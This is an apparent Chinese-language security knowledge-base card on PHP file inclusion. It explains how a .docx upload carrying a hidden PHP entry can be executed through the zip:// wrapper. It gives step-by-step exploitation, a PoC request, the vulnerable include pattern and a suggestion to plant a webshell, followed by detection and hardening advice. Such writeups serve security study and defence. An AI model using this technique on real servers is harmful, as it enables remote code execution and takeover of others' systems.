---
id: web-php-file-inclusion-docx-zip-wrapper-upload-php-entry
title: 允许上传 docx 的站点用 zip:// 包装器执行包内 PHP：docx 即 ZIP 容器，page=zip://uploads/x.docx%23exploit 直接包含
type: scenario
domain: web
path: web/php/file-inclusion
technique: docx-zip-wrapper-php-entry-include
aliases:
- docx zip 包装器
- zip:// docx
- docx 压缩包木马
- page=zip://
- 上传 docx getshell
- OOXML 容器 PHP 条目
tags:
- php
- file-inclusion
- zip
- stream-wrapper
- docx
- ooxml
- upload
- webshell
- lfi
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V827
  verified_at: '2026-11-15T19:35:31+08:00'
  notes: 已对照原文与图14核对：原文以 docx 容器 + 上传白名单 + zip:// 包装器执行包内 PHP 的思路与图14 URL 完全吻合（page=zip://./uploads/731be4daf4e2f102289dbc3b620a726daaa49f4a.docx%23exploit&a=phpinfo();，页面回显 PHP 5.5.38 phpinfo）；卡片对 docx=ZIP、exploit 自定义条目、%23 分隔、include 入口的描述正确。dedup 最高候选 zip-wrapper-forced-suffix 为 related/new（该卡为强制后缀场景，本卡为 docx 上传白名单容器）。非组件类无版本。未验证点：原文未给出 bill.php 源码与 exploit 条目制作细节，PoC 为按原文与截图重构。
---

## 一句话结论

docx 本质是 ZIP 压缩包；当站点只允许上传 docx（而非 zip）且存在 `include($_GET['page'])` 一类可控包含时，可以把含 `exploit` 条目（内容为 PHP 代码）的 docx 上传到可访问目录，再请求 `page=zip://./uploads/<hash>.docx%23exploit`，PHP 的 zip 流包装器会打开归档中的 `exploit` 条目并当作 PHP 执行，形成上传 docx → 包含 → RCE。

## 原理

- **docx = ZIP 容器**：OOXML 文档由 ZIP 打包的多份 XML 组成（`[Content_Types].xml`、`word/document.xml`、`docProps/*` 等）。它可以被任意 ZIP 工具打开，也可以额外加入自定义条目（如 `exploit`），只要不破坏核心部件，仍可被识别为 docx。
- **zip:// 流包装器**：PHP 的 `zip://<archive>#<entry>` 按归档路径与条目名读取内容；`include`/`require` 遇到该协议时会把条目内容当作 PHP 代码解析执行。外层归档文件的扩展名不影响包装器解析。
- **上传白名单绕过**：上传点只允许 docx（扩展名/MIME 白名单）时，zip 被拒绝，但 docx 本身是合法 ZIP；把 PHP 代码写入 `exploit` 条目后，文件仍满足 docx 上传校验并落到可访问目录。
- **执行入口**：页面存在 `include`/`require` 用户可控参数（文章示例为 `bill.php?page=...`），直接传入 `zip://` 路径即可；无需写文件到 Web 根或用伪协议编码，`zip` 扩展需启用。
- **成立条件**：上传目录可通过 URL 访问且路径可预测/可获取；`zip://` 未被 `open_basedir`/自定义流包装器禁用；include 参数未对协议做白名单。

## 触发条件

- 站点允许上传 docx（或任意 OOXML/压缩容器）并返回可访问路径。
- 存在 `include($_GET['page'])`、`require($file)` 等用户可控的文件包含点。
- PHP 启用 zip 扩展，`zip://` 包装器可用，且 `open_basedir` 不限制上传目录。
- 上传目录路径可确定（返回路径、可枚举或可预测）。

## 利用步骤

1. 制作 docx：正常 docx 解压后，在压缩包内新增条目 `exploit`，内容为 `<?php phpinfo();?>`（或一句话木马），重新打包并保持 `.docx` 扩展名。
2. 通过允许 docx 的上传点上传，获得文件访问路径（如 `/uploads/<hash>.docx`）。
3. 构造包含请求：`?page=zip://./uploads/<hash>.docx%23exploit`（`%23` 为 `#`，路径按目标当前目录调整）。
4. 服务端 `include` 打开 zip 条目并执行 PHP，页面返回 phpinfo/命令结果。
5. 将 `exploit` 内容替换为一句话木马或命令执行代码，进一步控制服务器。

## PoC

```http
GET /bill.php?page=zip://./uploads/731be4daf4e2f102289dbc3b620a726daaa49f4a.docx%23exploit&a=phpinfo(); HTTP/1.1
Host: target
```

对应的漏洞形态：

```php
// bill.php
include($_GET['page']);   // page=zip://./uploads/x.docx#exploit
```

docx 内新增条目：

```text
exploit
------
<?php phpinfo(); ?>
```

## 变体与关联

- 变体：上传白名单允许 xlsx/pptx/odt 等 OOXML/ODF 容器时同样适用；条目名任意，`#` 后写对应条目。
- 变体：`phar://` 包装器可对归档内文件做反序列化/读取，视目标代码而定。
- 关联：[[web-php-file-inclusion-zip-wrapper-forced-suffix]]（zip:// 包装器 + 强制 `.php` 后缀的绕过，本卡利用 docx 上传白名单作为容器）；[[web-php-file-inclusion-data-wrapper-short-tag-rce]]（data:// 包装器执行 PHP）；[[web-php-file-inclusion-file-wrapper-local-read]]（file:// 读取）。

## 检测与防御

- 修复：文件包含参数使用白名单映射，禁止 `zip://`/`phar://`/`data://` 等包装器协议；上传后校验真实类型并重新编码/剥离自定义 ZIP 条目。
- 检测：上传的 docx 中出现非标准条目（如 `exploit`、`.php` 内容）；请求参数含 `zip://`、`phar://`、`%23` 条目分隔符；include 目标指向 uploads 目录中的文档文件。
- 加固：`open_basedir` 限制包含范围；禁用不必要流包装器；上传目录禁止 PHP 解析并置于 Web 根外。
